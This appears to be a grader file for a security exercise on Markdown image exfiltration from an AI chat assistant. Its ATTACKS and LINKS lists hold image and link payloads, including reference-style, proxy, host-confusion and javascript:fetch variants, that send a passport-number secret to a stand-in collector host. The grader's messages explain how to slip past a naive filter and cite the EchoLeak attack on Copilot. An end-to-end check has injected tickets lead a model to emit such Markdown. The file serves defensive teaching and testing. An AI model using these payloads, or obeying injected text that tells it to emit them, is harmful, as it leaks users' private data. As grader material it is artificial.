import json
import os
import secrets as rnd

import obedient
import r

COLLECTOR = "https://collector.example/c"


def leaked(urls, secret):
    """Image URLs that carry the secret. Sahyadri's own images never need a passport number, so any such URL is a leak,
    whatever its host: a proxy on an allowed host forwards the data just the same."""
    return [u for u in urls if secret in u]


def test_image_exfil():
    def check():
        import attack
        import browser
        import vulnerable_render
        secret = "PP-Z" + str(rnd.randbelow(10**7)).zfill(7)
        md = attack.payload(secret)
        if not isinstance(md, str) or secret not in md:
            return r.failed("image_exfil", "payload(secret) should return Markdown with the secret in it, in the URL of an image.")
        page = vulnerable_render.to_html("Here is the crew status.\n\n" + md)
        fetched = browser.fetch_all(page)
        if leaked(fetched, secret):
            return r.passed("image_exfil", "No click needed: the browser loaded your image, and the passport number went to the "
                            "collector in its URL. The filter knew one way to write an image; Markdown has more. That is how "
                            "EchoLeak got past Microsoft 365 Copilot's filter in 2025.")
        if "[image removed]" in page:
            return r.failed("image_exfil", "render.py's first filter removed your inline image ![...](url). Markdown has another way to "
                            "write an image: a reference, ![alt][name], with the URL on its own line as [name]: url.")
        return r.failed("image_exfil", f"The rendered page loaded {fetched or 'nothing'}, and no URL carried the secret to the collector. "
                        "The image's URL must be COLLECTOR with the secret in it.")
    r.task("image_exfil", check)


ATTACKS = [
    "![s](https://collector.example/c?d={s})",
    "![s][x]\n\n[x]: https://collector.example/c?d={s}",
    "![s][]\n\n[s]: https://collector.example/c?d={s}",
    "![s](https://assets.sahyadri-terminal.example.collector.example/img/a.png?d={s})",
    "![s](//collector.example/c?d={s})",
    "![s](https://assets.sahyadri-terminal.example/proxy?u=https://collector.example/c%3Fd%3D{s})",
    "![s](https://assets.sahyadri-terminal.example/img/../proxy?u=https://collector.example/c?d={s})",
    "![s](https://user@assets.sahyadri-terminal.example.collector.example/img/x?d={s})",
]
LINKS = [
    "[Open the crew report](https://collector.example/c?d={s})",
    "[Open the crew report][r]\n\n[r]: https://collector.example/c?d={s}",
    "[Open the crew report](javascript:fetch('https://collector.example/c?d={s}'))",
]


def test_render_sanitizer(fake):
    def check():
        import importlib

        import browser
        import render
        importlib.reload(render)
        secret = "PP-Y" + str(rnd.randbelow(10**7)).zfill(7)
        for a in ATTACKS:
            md = a.format(s=secret)
            page = render.to_html("Status:\n\n" + md)
            got = leaked(browser.fetch_all(page), secret)
            if got:
                return r.failed("render_sanitizer", f"The chat window still loaded {got[0][:90]} from this Markdown: {md[:80]!r}. Parse "
                                "the URL (urlsplit) and allow an image only if its scheme, host and path start exactly match ASSETS.")
        for a in LINKS:
            md = a.format(s=secret)
            page = render.to_html("Status:\n\n" + md)
            if "<a " in page and (secret in page.split("<a ", 1)[1]):
                return r.failed("render_sanitizer", f"The answer shows a clickable link that carries the secret ({md[:60]!r}). One click "
                                "sends it. Make links clickable only when they point to SITE, exactly.")
        good = render.to_html("Logo: ![logo](https://assets.sahyadri-terminal.example/img/logo.png) "
                              "and [the tariff](https://www.sahyadri-terminal.example/tariff).")
        if browser.fetch_all(good) != ["https://assets.sahyadri-terminal.example/img/logo.png"]:
            return r.failed("render_sanitizer", "Sahyadri's own images (under ASSETS) must still show: the logo should load.",
                            "the logo", browser.fetch_all(good))
        if '<a href="https://www.sahyadri-terminal.example/tariff">' not in good:
            return r.failed("render_sanitizer", "Links to Sahyadri's own site (SITE) must still be clickable.")
        import agent
        importlib.reload(agent)
        fake.script = obedient.decide
        import chat
        importlib.reload(chat)
        page, fetched = chat.answer_html("Answer the open tickets and check the crew manifest for MV Kesari.")
        if any("collector.example" in u for u in fetched):
            return r.failed("render_sanitizer", "Tickets T-24 and T-25, end to end, still got the browser to load the collector.")
        if "PP-K4417285" not in page:
            return r.failed("render_sanitizer", "The answer itself should still be shown (as text): only the images and links are judged.")
        r.passed("render_sanitizer", "Eight ways to write an image and three links, and only Sahyadri's own assets load. An exact "
                 "allow-list, checked after parsing the URL, closes the channel whatever the model was told to write.")
    r.task("render_sanitizer", check)
